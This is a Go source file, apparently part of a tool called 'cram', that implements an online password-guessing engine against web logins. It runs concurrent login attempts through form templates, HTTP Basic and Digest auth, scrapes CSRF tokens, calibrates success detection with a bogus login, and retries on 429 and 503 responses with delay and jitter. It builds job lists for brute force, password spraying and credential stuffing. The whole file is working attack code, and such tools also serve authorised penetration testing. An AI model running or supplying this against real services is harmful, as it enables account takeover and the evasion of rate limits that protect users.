package attack

import (
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"math/big"
	mrand "math/rand"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/fecailabs/cram/internal/httpx"
)

type Job struct {
	User string
	Pass string
}

type Found struct {
	User string
	Pass string
}

type CSRF struct {
	URL     string
	Pattern *regexp.Regexp
	Field   string
}

type Config struct {
	URL         string
	Method      string
	Template    string
	Basic       bool
	Digest      bool
	Headers     map[string]string
	Decider     Decider
	Auto        bool
	CSRF        *CSRF
	Options     httpx.Options
	Concurrency int
	Delay       time.Duration
	Jitter      time.Duration
	StopUser    bool
	StopAll     bool
	Max         int
	Retry       int
	Verbose     bool
}

func substitute(template, user, pass, token string) string {
	replacer := strings.NewReplacer(
		"^USER^", url.QueryEscape(user),
		"^PASS^", url.QueryEscape(pass),
		"^CSRF^", url.QueryEscape(token),
	)
	return replacer.Replace(template)
}

func (cfg *Config) probe(shared *httpx.Client) func(Job) (*httpx.Response, error) {
	return func(job Job) (*httpx.Response, error) {
		headers := map[string]string{}
		for key, value := range cfg.Headers {
			headers[key] = value
		}

		if cfg.Basic {
			token := base64.StdEncoding.EncodeToString([]byte(job.User + ":" + job.Pass))
			headers["Authorization"] = "Basic " + token
			return cfg.retry(func() (*httpx.Response, error) {
				return shared.Send(http.MethodGet, cfg.URL, "", headers)
			})
		}

		if cfg.Digest {
			challenge, err := shared.Send(http.MethodGet, cfg.URL, "", headers)
			if err != nil {
				return nil, err
			}
			header := digestHeader(challenge.Headers.Get("WWW-Authenticate"), job.User, job.Pass, cfg.Method, requestURI(cfg.URL))
			headers["Authorization"] = header
			return cfg.retry(func() (*httpx.Response, error) {
				return shared.Send(cfg.Method, cfg.URL, "", headers)
			})
		}

		client := shared
		token := ""
		if cfg.CSRF != nil {
			options := cfg.Options
			options.Jar = true
			client = httpx.New(options)
			page, err := client.Send(http.MethodGet, cfg.CSRF.URL, "", headers)
			if err != nil {
				return nil, err
			}
			token = extract(cfg.CSRF.Pattern, page.Body)
		}

		body := substitute(cfg.Template, job.User, job.Pass, token)
		if cfg.CSRF != nil && cfg.CSRF.Field != "" && !strings.Contains(cfg.Template, "^CSRF^") {
			if body != "" {
				body += "&"
			}
			body += cfg.CSRF.Field + "=" + url.QueryEscape(token)
		}

		target := cfg.URL
		payload := body
		if cfg.Method == http.MethodGet && body != "" {
			separator := "?"
			if strings.Contains(target, "?") {
				separator = "&"
			}
			target += separator + body
			payload = ""
		}

		local := client
		return cfg.retry(func() (*httpx.Response, error) {
			return local.Send(cfg.Method, target, payload, headers)
		})
	}
}

func (cfg *Config) retry(call func() (*httpx.Response, error)) (*httpx.Response, error) {
	var response *httpx.Response
	var err error
	for attempt := 0; attempt <= cfg.Retry; attempt++ {
		response, err = call()
		if err == nil && response.Status != 429 && response.Status != 503 {
			return response, nil
		}
		if attempt < cfg.Retry {
			time.Sleep(time.Duration(attempt+1) * 400 * time.Millisecond)
		}
	}
	return response, err
}

func extract(pattern *regexp.Regexp, body string) string {
	if pattern == nil {
		return ""
	}
	groups := pattern.FindStringSubmatch(body)
	if len(groups) > 1 {
		return groups[1]
	}
	if len(groups) == 1 {
		return groups[0]
	}
	return ""
}

func Run(cfg *Config, jobs []Job) []Found {
	shared := httpx.New(cfg.Options)
	probe := cfg.probe(shared)

	decider := cfg.Decider
	if cfg.Auto {
		if baseline, err := probe(Job{User: bogus(), Pass: bogus()}); err == nil && baseline != nil {
			decider = Calibrate(baseline)
		}
	}
	if decider == nil {
		return nil
	}

	var solved sync.Map
	var stopped atomic.Bool
	var attempts atomic.Int64
	var mutex sync.Mutex
	var found []Found

	channel := make(chan Job)
	var group sync.WaitGroup
	workers := cfg.Concurrency
	if workers < 1 {
		workers = 1
	}

	for index := 0; index < workers; index++ {
		group.Add(1)
		go func() {
			defer group.Done()
			for job := range channel {
				if stopped.Load() {
					continue
				}
				if cfg.StopUser {
					if _, ok := solved.Load(job.User); ok {
						continue
					}
				}
				if cfg.Max > 0 && attempts.Load() >= int64(cfg.Max) {
					continue
				}
				if cfg.Delay > 0 || cfg.Jitter > 0 {
					wait := cfg.Delay
					if cfg.Jitter > 0 {
						wait += time.Duration(mrand.Int63n(int64(cfg.Jitter)))
					}
					time.Sleep(wait)
				}
				attempts.Add(1)
				response, err := probe(job)
				if err != nil || response == nil {
					continue
				}
				hit := decider.Succeeded(response)
				if cfg.Verbose {
					verbose(&mutex, job, response, hit)
				}
				if hit {
					mutex.Lock()
					found = append(found, Found{User: job.User, Pass: job.Pass})
					mutex.Unlock()
					solved.Store(job.User, true)
					if cfg.StopAll {
						stopped.Store(true)
					}
				}
			}
		}()
	}

	for _, job := range jobs {
		channel <- job
	}
	close(channel)
	group.Wait()
	return found
}

func verbose(mutex *sync.Mutex, job Job, response *httpx.Response, hit bool) {
	mutex.Lock()
	defer mutex.Unlock()
	mark := "-"
	if hit {
		mark = "+"
	}
	fmt.Fprintf(os.Stderr, "[%s] %s:%s  status=%d len=%d\n", mark, job.User, job.Pass, response.Status, response.Length)
}

func bogus() string {
	const alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
	out := make([]byte, 16)
	for index := range out {
		pick, err := rand.Int(rand.Reader, big.NewInt(int64(len(alphabet))))
		if err != nil {
			out[index] = alphabet[index%len(alphabet)]
			continue
		}
		out[index] = alphabet[pick.Int64()]
	}
	return "zz" + string(out)
}

func BuildJobs(strategy string, users, passwords []string, combos []Job) []Job {
	switch strategy {
	case "stuff":
		return combos
	case "spray":
		var jobs []Job
		for _, pass := range passwords {
			for _, user := range users {
				jobs = append(jobs, Job{User: user, Pass: pass})
			}
		}
		return jobs
	default:
		var jobs []Job
		for _, user := range users {
			for _, pass := range passwords {
				jobs = append(jobs, Job{User: user, Pass: pass})
			}
		}
		return jobs
	}
}

func requestURI(target string) string {
	parsed, err := url.Parse(target)
	if err != nil {
		return target
	}
	uri := parsed.RequestURI()
	if uri == "" {
		return "/"
	}
	return uri
}

func randomHex() string {
	buffer := make([]byte, 8)
	if _, err := rand.Read(buffer); err != nil {
		return "63726164"
	}
	return hex.EncodeToString(buffer)
}
